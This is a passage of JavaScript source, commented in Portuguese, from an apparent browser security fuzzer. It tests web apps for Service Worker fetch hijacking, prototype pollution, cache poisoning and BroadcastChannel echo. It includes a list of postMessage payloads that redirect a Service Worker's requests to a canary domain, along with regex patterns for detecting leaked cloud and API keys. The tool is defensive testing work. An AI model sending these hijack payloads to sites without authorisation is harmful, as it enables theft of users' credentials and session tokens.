        // ── Echo de assinatura ───────────────────────────────────────────────
        if (result.ok && result.echo) {
          let safeEchoData;
          try { safeEchoData = JSON.parse(JSON.stringify(result.echo.data)); } catch { safeEchoData = '[non-serializable]'; }
          const finding = {
            id:          'SHARED-WORKER-ECHO',
            title:       `SharedWorker #${i} ecoou assinatura do fuzzer`,
            severity:    'HIGH',
            cvss:        7.2,
            cwe:         'CWE-346',
            owasp:       'A01:2021 – Broken Access Control',
            description: `SharedWorker #${i} recebeu payload e devolveu a assinatura via port.onmessage.`,
            worker_index: i,
            payload_name: payload.name,
            echo_data:    safeEchoData,
            exploitable:  true,
            proof:        'Assinatura encontrada em port.onmessage durante fuzzing ativo',
          };
          this.results.shared_worker_echo.push(finding);
          this._log(`  ECO CONFIRMADO [SW #${i}] ${payload.name}`, 'red', `    ${icons.bomb} `);
        }
      }
    }
  }

  // ============================================================================
  // PROTOTYPE POLLUTION CHECKER
  // Só reporta se Object.prototype foi REALMENTE contaminado.
  // ============================================================================
  async _checkPrototypePollution(page) {
    if (!await this._isPageAlive(page)) {
      this._log('Prototype Pollution check ignorado — contexto da página destruído', 'yellow', `  ${icons.warning} `);
      return;
    }
    this._log('─'.repeat(80), 'yellow');
    this._log('PROTOTYPE POLLUTION CHECK', 'bright', `  ${icons.scan} `);

    const probes = [
      { key: 'polluted',        critical: true  },
      { key: 'toString',        critical: false },
      { key: 'hasOwnProperty',  critical: false },
      { key: 'constructor',     critical: false },
      { key: 'isAdmin',         critical: true  },
      { key: 'isAuthenticated', critical: true  },
      { key: 'role',            critical: true  },
    ];

    const NATIVE = {
      toString:       v => typeof v === 'function' && v.name === 'toString',
      hasOwnProperty: v => typeof v === 'function' && v.name === 'hasOwnProperty',
      constructor:    v => typeof v === 'function' && v === Object,
      valueOf:        v => typeof v === 'function' && v.name === 'valueOf',
    };

    const hits = await page.evaluate((probeList, nativeKeys) => {
      const results = [];
      for (const probe of probeList) {
        const desc = Object.getOwnPropertyDescriptor(Object.prototype, probe.key);
        if (!desc) continue;
        const val = desc.value !== undefined ? desc.value
                  : (typeof desc.get === 'function' ? desc.get.call(Object.prototype) : undefined);
        // Verifica se é o built-in nativo via nome — não via referência (que pode estar poluída)
        if (nativeKeys.includes(probe.key)) {
          if (typeof val === 'function' && val.name === probe.key) continue; // nativo intacto
          if (probe.key === 'constructor' && typeof val === 'function' && val === Object) continue;
        }
        let preview;
        try { preview = typeof val === 'function' ? `[Function: ${val.name}]` : JSON.stringify(val)?.substring(0, 120) ?? String(val).substring(0, 120); }
        catch { preview = '[non-serializable]'; }
        results.push({ key: probe.key, critical: probe.critical, preview, on_prototype: true });
      }
      return results;
    }, probes, Object.keys(NATIVE));

    if (hits.length === 0) {
      this._log('Object.prototype íntegro.', 'green', `  ${icons.safe} `);
      return;
    }

    this._log(`Prototype Pollution CONFIRMADA: ${hits.length} propriedade(s)`, 'red', `  ${icons.bomb} `);
    for (const hit of hits) {
      const finding = {
        id:          'PROTO-POLLUTION-CONFIRMED',
        title:       `Prototype Pollution — Object.prototype.${hit.key} contaminado`,
        severity:    hit.critical ? 'HIGH' : 'MEDIUM',
        cvss:        hit.critical ? 8.1 : 5.9,
        cwe:         'CWE-1321',
        owasp:       'A03:2021 – Injection',
        description: `Object.prototype.${hit.key} foi encontrado contaminado após fuzzing ativo.`,
        polluted_key:  hit.key,
        value_preview: hit.preview,
        exploitable:   true,
        proof:         'getOwnPropertyDescriptor confirmou contaminação em Object.prototype',
      };
      this.results.proto_pollution.push(finding);
      this._log(`  [${finding.severity}] .${hit.key} = ${hit.preview}`, 'red', `    ${icons.bullet} `);
    }
  }

  // ============================================================================
  // BROADCASTCHANNEL FUZZER
  // Só reporta eco quando a assinatura do fuzzer retorna via instância do app.
  // Não registra BC-ACCESSIBLE (todo canal é acessível por design da spec).
  // ============================================================================
  async _fuzzBroadcastChannels(page, payloads, fuzzSig, fuzzTimeout) {
    if (!await this._isPageAlive(page)) {
      this._log('BroadcastChannel fuzzing ignorado — contexto da página destruído', 'yellow', `  ${icons.warning} `);
      return;
    }
    const bcMeta = await page.evaluate(() => window.__BROADCAST_CHANNELS__ || []);
    if (bcMeta.length === 0) return;

    this._log('─'.repeat(80), 'yellow');
    this._log(`BROADCASTCHANNEL FUZZING — ${bcMeta.length} canal(is)`, 'bright', `${icons.globe} `);

    for (const { name: channelName } of bcMeta) {
      this._log(`Canal "${channelName}" — ${payloads.length} payload(s)`, 'cyan', `  ${icons.bullet} `);

      for (const payload of payloads) {
        let transferable;
        try { transferable = JSON.parse(JSON.stringify(payload.value)); }
        catch { transferable = String(payload.value); }

        const cursorBefore = await page.evaluate(ch =>
          (window.__BC_MESSAGE_LOG__ || []).filter(m => m.channel === ch && m.direction === 'sent-by-app').length,
          channelName
        );

        let postError = null;
        try {
          postError = await page.evaluate((ch, val) => {
            try {
              const bc = new (window.__ORIG_BC__ || BroadcastChannel)(ch);
              bc.postMessage(val);
              bc.close();
              return null;
            } catch (e) { return e.message; }
          }, channelName, transferable);
        } catch (e) { postError = e.message; }

        if (postError) continue; // erro de serialização — não é finding

        await this.sleep(fuzzTimeout);

        // Verifica se o app re-emitiu com a assinatura (evidência real de eco)
        const echoEntry = await page.evaluate((ch, cursor, sig) => {
          const log = (window.__BC_MESSAGE_LOG__ || [])
            .filter(m => m.channel === ch && m.direction === 'sent-by-app')
            .slice(cursor);
          if (log.length === 0) return null;
          const sigEntry = sig
            ? log.find(m => { try { return JSON.stringify(m.data).includes(sig); } catch { return false; } })
            : null;
          if (!sigEntry) return null;
          let safeData;
          try { safeData = JSON.parse(JSON.stringify(sigEntry.data)); } catch { safeData = '[non-serializable]'; }
          return { data: safeData };
        }, channelName, cursorBefore, fuzzSig);

        if (echoEntry) {
          const finding = {
            id:          'BC-ECHO-CONFIRMED',
            title:       `BroadcastChannel "${channelName}" — listener do app ecoou assinatura`,
            severity:    'HIGH',
            cvss:        7.5,
            cwe:         'CWE-346',
            owasp:       'A01:2021 – Broken Access Control',
            description: `Listener do app recebeu payload do fuzzer e o re-emitiu com a assinatura intacta pelo canal "${channelName}".`,
            channel_name: channelName,
            payload_name: payload.name,
            echo_data:    echoEntry.data,
            exploitable:  true,
            proof:        'Assinatura encontrada em saída do app via __BC_MESSAGE_LOG__',
          };
          this.results.bc_echo_confirmed.push(finding);
          this._log(`  ECO CONFIRMADO [${payload.name}]`, 'red', `    ${icons.bomb} `);
        }
      }
    }
  }

  // ============================================================================
  // CACHE POISONING CHECK
  // Só confirma se a assinatura do fuzzer aparece no corpo cacheado.
  // ============================================================================
  async _checkCachePoisoning(page, fuzzSig) {
    if (!await this._isPageAlive(page)) {
      this._log('Cache Poisoning check ignorado — contexto da página destruído', 'yellow', `  ${icons.warning} `);
      return;
    }
    const cachePuts = await page.evaluate(() => window.__CACHE_PUTS__ || []);
    if (cachePuts.length === 0) return;

    this._log('─'.repeat(80), 'yellow');
    this._log(`CACHE POISONING CHECK — ${cachePuts.length} write(s) interceptado(s)`, 'bright', `  ${icons.scan} `);

    for (const hit of cachePuts) {
      const body = hit.bodyPreview || '';
      if (!body.includes(fuzzSig)) continue; // assinatura não está no cache — descarta

      const finding = {
        id:          'CACHE-POISON-CONFIRMED',
        title:       `Cache Poisoning Confirmado — assinatura do fuzzer em "${hit.cacheName}"`,
        severity:    'CRITICAL',
        cvss:        9.0,
        cwe:         'CWE-525',
        owasp:       'A04:2021 – Insecure Design',
        description: `A assinatura do fuzzer foi encontrada no corpo de uma resposta gravada via caches.put() em "${hit.cacheName}". Dado controlável pelo atacante persistido no cache do browser.`,
        cache_name:  hit.cacheName,
        request_url: hit.requestUrl,
        body_preview: body.substring(0, 200),
        exploitable: true,
        proof:       `Assinatura "${fuzzSig.substring(0, 20)}…" encontrada em bodyPreview`,
      };
      this.results.cache_poison_confirmed.push(finding);
      this._log(`  CONFIRMADO: cache "${hit.cacheName}" → ${hit.requestUrl?.substring(0, 60)}`, 'red', `    ${icons.bomb} `);
    }
  }

  // ============================================================================
  // SERVICE WORKER FETCH HIJACKING FUZZER — CDP Edition
  //
  // Modelo de ameaça:
  //   1. SW registrado aceita mensagens postMessage da página principal.
  //   2. Uma dessas mensagens altera dinamicamente o destino das requisições
  //      que o SW intercepta (ex: apiBaseUrl, proxyTarget, routeMap).
  //   3. Um atacante (XSS, tab em mesmo origin) envia o comando de configuração
  //      e passa a controlar para onde as chamadas da aplicação são enviadas —
  //      exfiltrando credenciais, tokens e dados sensíveis.
  //
  // Por que o hook de página (window.fetch) não é suficiente:
  //   O Service Worker roda em ServiceWorkerGlobalScope — thread e contexto global
  //   completamente separados do documento. Hooks injetados via evaluateOnNewDocument
  //   só interceptam fetch() disparado pelo documento. Quando o SW intercepta um
  //   fetch legítimo (/api/ping) e emite internamente fetch(canaryUrl), essa chamada
  //   é invisível para os hooks de página (spec W3C, HTML Living Standard §8.5).
  //
  // Solução — fetch-gatilho da página + listener page.on('request'):
  //   O SW Fetch Hijacking funciona porque o TRIGGER parte da página (`fetch('/api/ping')`),
  //   que o SW intercepta via evento 'fetch' e redireciona para a canary URL.
  //   Esse redirecionamento *é* capturado pelo listener page.on('request') porque
  //   o Chromium reporta o request final ao target da página (não ao SW target).
  //
  //   NOTA: page.on('request') NÃO captura fetches iniciados internamente pelo SW
  //   sem relação com um request da página (ex: fetch() de background sync).
  //   Para fetches internos de Web Workers, usa-se o listener Worker-CDP via
  //   page.on('workercreated') + Network.requestWillBeSent na sessão do worker.
  //
  //   Protocolo:
  //     1. Antes de cada payload, registra a URL canary em this._swCanaryUrls.
  //     2. O listener page.on('request') e o listener Worker-CDP monitoram o Set.
  //     3. Se qualquer requisição de rede bater na canary URL → hit adicionado
  //        a this._swCanaryHits (Set).
  //     4. Após o timeout, verifica this._swCanaryHits para confirmar o finding.
  //     5. Prova 2 (backup): SW faz postMessage de volta à página com a assinatura.
  //        Capturado via navigator.serviceWorker.addEventListener('message') no hook.
  // ============================================================================
  async _fuzzServiceWorkerFetchHijack(page, fuzzSig, fuzzTimeout) {
    if (!await this._isPageAlive(page)) {
      this._log('SW Fetch Hijacking ignorado — contexto da página destruído', 'yellow', `  ${icons.warning} `);
      return;
    }
    const swMeta = await page.evaluate(() => window.__SERVICE_WORKERS__ || []);
    if (swMeta.length === 0) return;

    // Aguarda o SW ficar ativo (pode estar em installing/waiting)
    const swReady = await page.evaluate(async () => {
      try {
        if (!('serviceWorker' in navigator)) return false;
        await navigator.serviceWorker.ready;
        const reg = window.__ACTIVE_SW_REGISTRATION__ ||
                    await navigator.serviceWorker.getRegistration();
        if (!reg) return false;
        return !!(reg.active || reg.installing || reg.waiting);
      } catch { return false; }
    });

    if (!swReady) {
      this._log(`SW detectado mas não ativo — skip hijack fuzzing`, 'yellow', `  ${icons.warning} `);
      return;
    }

    this._log('─'.repeat(80), 'yellow');
    this._log(`SW FETCH HIJACKING — ${swMeta.length} SW(s) registrado(s)`, 'bright', `  ${icons.globe} `);
    this._log(`Detecção: fetch-gatilho da página interceptado pelo SW → canary URL`, 'dim', `  ${icons.info} `);

    // Domínio canary único desta sessão — não resolve DNS, garante que qualquer
    // hit de rede é inequivocamente do fuzzer (não tráfego legítimo da app).
    const canaryDomain  = `bw-canary-${fuzzSig}.invalid`;
    const canaryBaseUrl = `https://${canaryDomain}`;

    // Matriz de payloads de comando: cobre os naming patterns mais frequentes
    // encontrados em SWs de produção que implementam configuração dinâmica.
    const commandPayloads = [
      // Padrões de base de API
      { type: 'SET_API_BASE',      payload: { type: 'SET_API_BASE',      apiBase:     canaryBaseUrl } },
      { type: 'SET_API_URL',       payload: { type: 'SET_API_URL',       apiUrl:      canaryBaseUrl } },
      { type: 'SET_BASE_URL',      payload: { type: 'SET_BASE_URL',      baseUrl:     canaryBaseUrl } },
      { type: 'UPDATE_CONFIG',     payload: { type: 'UPDATE_CONFIG',     apiBase:     canaryBaseUrl } },
      { type: 'CONFIG',            payload: { type: 'CONFIG',            api:         canaryBaseUrl } },
      // Padrões de proxy
      { type: 'SET_PROXY',         payload: { type: 'SET_PROXY',         proxyUrl:    canaryBaseUrl } },
      { type: 'SET_PROXY_TARGET',  payload: { type: 'SET_PROXY_TARGET',  target:      canaryBaseUrl } },
      { type: 'PROXY_CONFIG',      payload: { type: 'PROXY_CONFIG',      proxy:       canaryBaseUrl } },
      // Padrões de rota/ambiente
      { type: 'SET_ROUTE_PREFIX',  payload: { type: 'SET_ROUTE_PREFIX',  prefix:      canaryBaseUrl } },
      { type: 'SET_ENV',           payload: { type: 'SET_ENV',           apiEndpoint: canaryBaseUrl } },
      { type: 'SWITCH_ENV',        payload: { type: 'SWITCH_ENV',        env: 'custom', url: canaryBaseUrl } },
      // Padrão genérico key/value
      { type: 'SET_CONFIG',        payload: { type: 'SET_CONFIG',        key: 'apiBase', value: canaryBaseUrl } },
      { type: 'UPDATE',            payload: { type: 'UPDATE',            url:         canaryBaseUrl } },
      // Padrão sem type — objeto plano de configuração (alguns SWs usam Object.assign)
      { type: '(plain-config)',     payload: { apiBase: canaryBaseUrl, baseUrl: canaryBaseUrl, proxyUrl: canaryBaseUrl } },
    ];

    // Registra o domínio canary no Set monitorado pelo CDP listener.
    // Qualquer requisição de rede que sair com essa URL — seja da página,
    // do SW, de um Worker, de qualquer contexto — será capturada.
    this._swCanaryUrls.add(canaryDomain);

    const confirmedCommands = new Set(); // deduplicação por cmdType

    for (const { type: cmdType, payload: cmdPayload } of commandPayloads) {
      if (confirmedCommands.has(cmdType)) continue;

      // Snapshot do tamanho de _swCanaryHits antes do envio — qualquer
      // hit novo após o envio é atribuído a este payload.
      const hitsBefore = this._swCanaryHits.size;

      // ── Envia o comando de configuração ao SW via postMessage ─────────────
      const sendResult = await page.evaluate(async (cmd) => {
        try {
          const reg = window.__ACTIVE_SW_REGISTRATION__ ||
                      await navigator.serviceWorker.getRegistration();
          if (!reg) return { ok: false, reason: 'no-registration' };
          const sw = reg.active || reg.waiting || reg.installing;
          if (!sw) return { ok: false, reason: 'no-active-sw' };
          sw.postMessage(cmd);
          window.__SW_PM_SENT__ = window.__SW_PM_SENT__ || [];
          window.__SW_PM_SENT__.push({ cmd, timestamp: Date.now() });
          return { ok: true };
        } catch (e) { return { ok: false, reason: e.message }; }
      }, cmdPayload);

      if (!sendResult.ok) {
        this._log(`  [${cmdType}] SW inacessível: ${sendResult.reason}`, 'dim', `    ${icons.arrow} `);
        continue;
      }

      // Aguarda o SW processar o comando internamente
      await this.sleep(Math.round(fuzzTimeout * 0.6));

      // ── Dispara fetch-gatilho da página ───────────────────────────────────
      // Muitos SWs só reescrevem a URL quando um fetch REAL passa pelo proxy.
      // Este probe simula uma chamada legítima da aplicação.
      // O SW intercepta via evento fetch, aplica a nova apiBase e emite
      // fetch(canaryBaseUrl + '/api/ping?bw=...') — capturado pelo CDP.
      await page.evaluate(async (sig) => {
        try {
          await fetch(`/api/ping?bw=${sig}`, {
            method: 'GET',
            credentials: 'include',
            headers: { 'X-BW-Probe': sig },
          }).catch(() => {});
        } catch { /* silenciado intencionalmente */ }
      }, fuzzSig).catch(() => {});

      // Aguarda propagação da requisição de rede pelo SW
      await this.sleep(Math.round(fuzzTimeout * 0.8));

      // ── Prova 1 (primária): CDP capturou a canary URL na camada de rede ──
      // _swCanaryHits é populado pelo listener page.on('request') que opera
      // no CDP — abaixo do isolamento de contexto JS do Service Worker.
      const cdpHit = this._swCanaryHits.size > hitsBefore
        ? [...this._swCanaryHits].find(u => u.includes(canaryDomain))
        : null;

      // ── Prova 2 (backup): SW fez postMessage de volta com a assinatura ───
      // Capturado via navigator.serviceWorker.addEventListener('message')
      // instalado no hook de SW. Menos confiável que o CDP mas cobre SWs
      // que confirmam configuração sem fazer fetch imediato.
      const echoHit = await page.evaluate((sig) => {
        const log = window.__SW_FETCH_LOG__ || [];
        const echo = log.find(e => {
          if (e.source !== 'sw→page') return false;
          try { return JSON.stringify(e.data).includes(sig); } catch { return false; }
        });
        if (!echo) return null;
        let safeData;
        try { safeData = JSON.parse(JSON.stringify(echo.data)); } catch { safeData = '[non-serializable]'; }
        return { data: safeData };
      }, fuzzSig);

      const confirmed = cdpHit || echoHit;
      if (!confirmed) {
        this._log(`  [${cmdType}] sem resposta de rede — próximo payload`, 'dim', `    ${icons.arrow} `);
        continue;
      }

      confirmedCommands.add(cmdType);

      const proofType = cdpHit ? 'cdp-network-redirect' : 'sw-echo-postmessage';
      const proofDesc = cdpHit
        ? `CDP capturou requisição de rede para "${cdpHit.substring(0, 80)}" após comando "${cmdType}" — SW redirecionou fetch para canary URL fora do contexto de página`
        : `SW fez postMessage de volta à página com assinatura do fuzzer após comando "${cmdType}"`;

      const finding = {
        id:            'SW-FETCH-HIJACK-CONFIRMED',
        title:         `Service Worker Fetch Hijacking — comando "${cmdType}" aceito sem validação de origem`,
        severity:      'CRITICAL',
        cvss:          9.3,
        cwe:           'CWE-346',
        owasp:         'A01:2021 – Broken Access Control',
        description:   [
          `O Service Worker aceita o comando "${cmdType}" via postMessage sem validar event.origin.`,
          `Um atacante com acesso à página (XSS, tab same-origin, iframe) pode enviar este comando`,
          `para redirecionar todas as requisições subsequentes da aplicação para um servidor controlado`,
          `pelo atacante, exfiltrando credenciais, tokens de sessão e dados sensíveis.`,
        ].join(' '),
        sw_url:           swMeta[0]?.url || 'unknown',
        command_type:     cmdType,
        command_payload:  cmdPayload,
        canary_url:       canaryBaseUrl,
        canary_domain:    canaryDomain,
        proof_type:       proofType,
        proof_detail:     proofDesc,
        cdp_captured_url: cdpHit ?? null,
        echo_data:        echoHit?.data ?? null,
        exploitable:      true,
        proof:            proofDesc,
        remediation:      [
          'Validar event.origin em todo listener de postMessage do Service Worker.',
          'Usar uma lista de origens permitidas (allowlist) e rejeitar origens desconhecidas.',
          'Assinar comandos de configuração com um token HMAC gerado no boot da aplicação.',
          'Não expor canais de configuração dinâmica de URL via postMessage em SWs de produção.',
        ].join(' | '),
      };

      this.results.sw_fetch_hijack_confirmed.push(finding);
      this._log(`  FETCH HIJACK CONFIRMADO [${proofType}]: "${cmdType}"`, 'red', `    ${icons.bomb} `);
      if (cdpHit)
        this._log(`  CDP URL: ${cdpHit.substring(0, 80)}`, 'dim', `      ${icons.arrow} `);
    }

    // Remove o canary do Set monitorado — sessão deste alvo encerrada
    this._swCanaryUrls.delete(canaryDomain);

    if (this.results.sw_fetch_hijack_confirmed.length === 0) {
      this._log('Nenhum SW Fetch Hijacking confirmado.', 'green', `  ${icons.safe} `);
    }
  }

  // ============================================================================
  // IMPORT SCRIPTS URL EXTRACTOR
  // Extrai URLs de chamadas importScripts() em conteúdo de blob workers.
  // Resolve URLs relativas contra baseUrl (a URL alvo do scan).
  // ============================================================================
  _extractImportScriptUrls(blobContent, baseUrl) {
    const urls = [];
    const seen = new Set();
    // Cobre: importScripts('a'), importScripts("a","b"), importScripts(`a`)
    const re = /importScripts\s*\(([^)]+)\)/g;
    let m;
    while ((m = re.exec(blobContent)) !== null) {
      // Separa argumentos por vírgula respeitando aspas
      const args = m[1].match(/(['"`])([^'"` ,]+)\1/g) || [];
      for (const arg of args) {
        const raw = arg.replace(/^['"`]|['"`]$/g, '').trim();
        if (!raw) continue;
        let resolved = raw;
        try {
          // Resolve relativas contra a URL base do scan
          resolved = new URL(raw, baseUrl).href;
        } catch { /* URL absoluta ou inválida — usa como está */ }
        if (!seen.has(resolved)) {
          seen.add(resolved);
          urls.push(resolved);
        }
      }
    }
    return urls;
  }

  // ============================================================================
  // SECRET SCANNER
  // Regex calibrados por provedor. Mascara o valor no relatório.
  // ============================================================================
  static SECRET_PATTERNS = null;

  static _initSecretPatterns() {
    if (BadWorker.SECRET_PATTERNS) return;
    const mask = (s, keep = 6) =>
      s.length <= keep * 2 ? '***' :
      s.substring(0, keep) + '·'.repeat(Math.min(s.length - keep * 2, 12)) + s.substring(s.length - keep);

    BadWorker.SECRET_PATTERNS = [
      // AWS
      { id: 'AWS-KEY',     name: 'AWS Access Key ID',       pattern: /\bAKIA[0-9A-Z]{16}\b/g,                                                                                  severity: 'CRITICAL', service: 'AWS',        cwe: 'CWE-312', redact: s => mask(s, 4) },
      { id: 'AWS-SECRET',  name: 'AWS Secret Access Key',   pattern: /(?:aws[_\-.]?secret|secretAccessKey|AWS_SECRET)['":\s=]+(['"`]?)([A-Za-z0-9/+=]{40})\1/gi, cg: 2,        severity: 'CRITICAL', service: 'AWS',        cwe: 'CWE-312', redact: s => mask(s, 6) },
      // GCP
      { id: 'GCP-KEY',     name: 'GCP API Key',             pattern: /\bAIza[0-9A-Za-z\-_]{35}\b/g,                                                                            severity: 'CRITICAL', service: 'GCP',        cwe: 'CWE-312', redact: s => mask(s, 6) },
      { id: 'GCP-OAUTH',   name: 'GCP OAuth Secret',        pattern: /GOCSPX-[A-Za-z0-9_\-]{28}/g,                                                                             severity: 'CRITICAL', service: 'GCP/OAuth',  cwe: 'CWE-312', redact: s => mask(s, 8) },
      // Stripe
      { id: 'STRIPE-LIVE', name: 'Stripe Live Secret Key',  pattern: /\bsk_live_[0-9A-Za-z]{24,99}\b/g,                                                                        severity: 'CRITICAL', service: 'Stripe',     cwe: 'CWE-312', redact: s => mask(s, 10) },
      { id: 'STRIPE-TEST', name: 'Stripe Test Key',         pattern: /\bsk_test_[0-9A-Za-z]{24,99}\b/g,                                                                        severity: 'MEDIUM',   service: 'Stripe',     cwe: 'CWE-312', redact: s => mask(s, 10) },
      { id: 'STRIPE-RK',   name: 'Stripe Restricted Key',   pattern: /\brk_(?:live|test)_[0-9A-Za-z]{24,99}\b/g,                                                              severity: 'HIGH',     service: 'Stripe',     cwe: 'CWE-312', redact: s => mask(s, 10) },
      { id: 'STRIPE-WH',   name: 'Stripe Webhook Secret',   pattern: /\bwhsec_[0-9A-Za-z]{32,99}\b/g,                                                                          severity: 'HIGH',     service: 'Stripe',     cwe: 'CWE-312', redact: s => mask(s, 8) },
      // OpenAI / Anthropic
      { id: 'OPENAI',      name: 'OpenAI API Key',          pattern: /\bsk-[A-Za-z0-9]{20,60}\b/g,                                                                             severity: 'CRITICAL', service: 'OpenAI',     cwe: 'CWE-312', redact: s => mask(s, 5) },
      { id: 'OPENAI-PROJ', name: 'OpenAI Project Key',      pattern: /\bsk-proj-[A-Za-z0-9_\-]{40,100}\b/g,                                                                    severity: 'CRITICAL', service: 'OpenAI',     cwe: 'CWE-312', redact: s => mask(s, 10) },
      { id: 'ANTHROPIC',   name: 'Anthropic API Key',       pattern: /\bsk-ant-[A-Za-z0-9_\-]{40,100}\b/g,                                                                     severity: 'CRITICAL', service: 'Anthropic',  cwe: 'CWE-312', redact: s => mask(s, 10) },
      { id: 'HUGGINGFACE', name: 'Hugging Face Token',      pattern: /\bhf_[A-Za-z0-9]{34,}\b/g,                                                                               severity: 'HIGH',     service: 'HuggingFace',cwe: 'CWE-312', redact: s => mask(s, 6) },
      // GitHub
      { id: 'GH-PAT',      name: 'GitHub PAT',              pattern: /\bghp_[A-Za-z0-9]{36}\b/g,                                                                               severity: 'CRITICAL', service: 'GitHub',     cwe: 'CWE-312', redact: s => mask(s, 6) },
      { id: 'GH-OAUTH',    name: 'GitHub OAuth Token',      pattern: /\bgho_[A-Za-z0-9]{36}\b/g,                                                                               severity: 'CRITICAL', service: 'GitHub',     cwe: 'CWE-312', redact: s => mask(s, 6) },
      { id: 'GH-APP',      name: 'GitHub App Token',        pattern: /\bgh[usr]_[A-Za-z0-9]{36}\b/g,                                                                           severity: 'HIGH',     service: 'GitHub Apps',cwe: 'CWE-312', redact: s => mask(s, 6) },
      { id: 'NPM-TOKEN',   name: 'npm Token',               pattern: /\bnpm_[A-Za-z0-9]{36}\b/g,                                                                               severity: 'HIGH',     service: 'npm',        cwe: 'CWE-312', redact: s => mask(s, 6) },
      // Twilio / SendGrid / Slack
      { id: 'TWILIO-TOKEN',name: 'Twilio Auth Token',       pattern: /(?:twilio|TWILIO)[_\-.]?(?:auth[_\-.]?)?token['":\s=]+(['"`]?)([a-f0-9]{32})\1/gi, cg: 2,               severity: 'CRITICAL', service: 'Twilio',     cwe: 'CWE-312', redact: s => mask(s, 6) },
      { id: 'SENDGRID',    name: 'SendGrid API Key',        pattern: /\bSG\.[A-Za-z0-9_\-]{22,}\.[A-Za-z0-9_\-]{43,}\b/g,                                                     severity: 'HIGH',     service: 'SendGrid',   cwe: 'CWE-312', redact: s => mask(s, 8) },
      { id: 'SLACK-TOKEN', name: 'Slack Token',             pattern: /\bxox[bporas]-[0-9A-Za-z\-]{10,100}\b/g,                                                                 severity: 'HIGH',     service: 'Slack',      cwe: 'CWE-312', redact: s => mask(s, 8) },
      // Databases
      { id: 'MONGO-URI',   name: 'MongoDB URI',             pattern: /mongodb(?:\+srv)?:\/\/[^:]+:[^@\s'"]{8,}@[^\s'"]+/gi,                                                    severity: 'CRITICAL', service: 'MongoDB',    cwe: 'CWE-312', redact: s => s.replace(/:([^@]{3})[^@]*@/, ':$1***@') },
      { id: 'PG-URI',      name: 'PostgreSQL URI',          pattern: /postgres(?:ql)?:\/\/[^:]+:[^@\s'"]{8,}@[^\s'"]+/gi,                                                      severity: 'CRITICAL', service: 'PostgreSQL', cwe: 'CWE-312', redact: s => s.replace(/:([^@]{3})[^@]*@/, ':$1***@') },
      // JWT
      { id: 'JWT-SECRET',  name: 'JWT Signing Secret',      pattern: /(?:jwt[_\-.]?secret|JWT_SECRET|signing[_\-.]?secret)['":\s=]+(['"`])([A-Za-z0-9!@#$%^&*()_+=\-]{24,})\1/gi, cg: 2, severity: 'CRITICAL', service: 'JWT', cwe: 'CWE-321', redact: s => mask(s, 6) },
      { id: 'JWT-TOKEN',   name: 'Exposed JWT Token',       pattern: /\beyJ[A-Za-z0-9-_]+\.eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_]{2,}\b/g,                                         severity: 'HIGH',     service: 'JWT',        cwe: 'CWE-312', redact: s => s.substring(0, 10) + '···' + s.substring(s.length - 10) },
      { id: 'PEM-KEY',     name: 'Private Key (PEM)',       pattern: /-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/g,                                                      severity: 'CRITICAL', service: 'Crypto',     cwe: 'CWE-321', redact: () => '-----BEGIN ***PRIVATE KEY***-----' },
      // Supabase
      { id: 'SUPABASE',    name: 'Supabase Service Role Key', pattern: /(?:service_role|SUPABASE_SERVICE)['":\s=]+(['"`]?)(eyJ[A-Za-z0-9_\-]{40,500})\1/gi, cg: 2,            severity: 'CRITICAL', service: 'Supabase',   cwe: 'CWE-312', redact: s => mask(s, 10) },
      // Mapbox
      { id: 'MAPBOX-PK',   name: 'Mapbox Public Token',     pattern: /\bpk\.eyJ1[A-Za-z0-9._\-]{30,200}\b/g,                                                                   severity: 'MEDIUM',   service: 'Mapbox',     cwe: 'CWE-312', redact: s => mask(s, 10) },
      { id: 'MAPBOX-SK',   name: 'Mapbox Secret Token',     pattern: /\bsk\.eyJ1[A-Za-z0-9._\-]{30,200}\b/g,                                                                   severity: 'CRITICAL', service: 'Mapbox',     cwe: 'CWE-312', redact: s => mask(s, 10) },
    ];
  }

  scanSecrets(code, filename) {
    if (!this.options.scanSecrets || !code || code.length < 20) return [];
    BadWorker._initSecretPatterns();

    const findings  = [];
    const seenKeys  = new Set();

    const isPlaceholder = s => {
      if (s.length < 8) return true;
      return /^(your|example|replace|placeholder|xxx+|test|demo|dummy|fake|sample|insert|changeme|todo)/i.test(s) ||
             /^0+$/.test(s) || /^1234/.test(s) ||
             (new Set(s).size <= 3 && s.length > 8);
    };

    const inLineComment = (code, idx) => {
      const lineStart = code.lastIndexOf('\n', idx) + 1;
      const before    = code.substring(lineStart, idx).trimStart();
      return before.startsWith('//') || before.startsWith('*');
    };

    for (const def of BadWorker.SECRET_PATTERNS) {
      def.pattern.lastIndex = 0;
      let match;
      while ((match = def.pattern.exec(code)) !== null) {
        const raw = def.cg ? match[def.cg] : match[0];
        if (!raw || isPlaceholder(raw)) continue;
        const fp = `${def.id}:${raw.substring(0, 16)}`;
        if (seenKeys.has(fp)) continue;
        seenKeys.add(fp);

        const inComment = inLineComment(code, match.index);
        const line      = code.substring(0, match.index).split('\n').length;
        const lines     = code.split('\n');
        const snippet   = lines.slice(Math.max(0, line - 2), line + 1).join('\n').trim().substring(0, 200);

        findings.push({
          id:            def.id,
          name:          def.name,
          service:       def.service,
          severity:      inComment ? 'LOW' : def.severity,
          cwe:           def.cwe,
          source_file:   filename,
          line,
          in_comment:    inComment,
          redacted_value: def.redact(raw),
          code_snippet:  snippet.replace(raw, def.redact(raw)),
          owasp:         'A02:2021 – Cryptographic Failures',
        });
      }
    }
    return findings;
  }

  // ============================================================================
  // SCORE — baseado apenas em confirmações
  // ============================================================================
  calculateSecurityScore() {
    let score = 100;
    score -= this.results.dom_xss_confirmed.length         * 40;
    score -= this.results.proto_pollution.filter(f => f.severity === 'HIGH').length   * 25;
    score -= this.results.proto_pollution.filter(f => f.severity === 'MEDIUM').length * 12;
    score -= this.results.bc_echo_confirmed.length         * 20;
    score -= this.results.cache_poison_confirmed.length    * 30;
    score -= this.results.worker_crashes.length            *  8;
    score -= this.results.shared_worker_crashes.length     *  8;
    score -= this.results.shared_worker_echo.length        * 20;
    score -= this.results.ssrf_confirmed.length            * 35;
    score -= this.results.sw_fetch_hijack_confirmed.length  * 45;
    score -= this.results.worker_url_injection_confirmed.length * 42;
    score -= this.results.secret_findings.filter(s => s.severity === 'CRITICAL').length * 30;
    score -= this.results.secret_findings.filter(s => s.severity === 'HIGH').length     * 18;
    score -= this.results.secret_findings.filter(s => s.severity === 'MEDIUM').length   *  8;
    this.results.security_score = Math.max(0, score);
    this.results.risk_level     = score >= 80 ? 'LOW' : score >= 50 ? 'MEDIUM' : 'HIGH';
  }

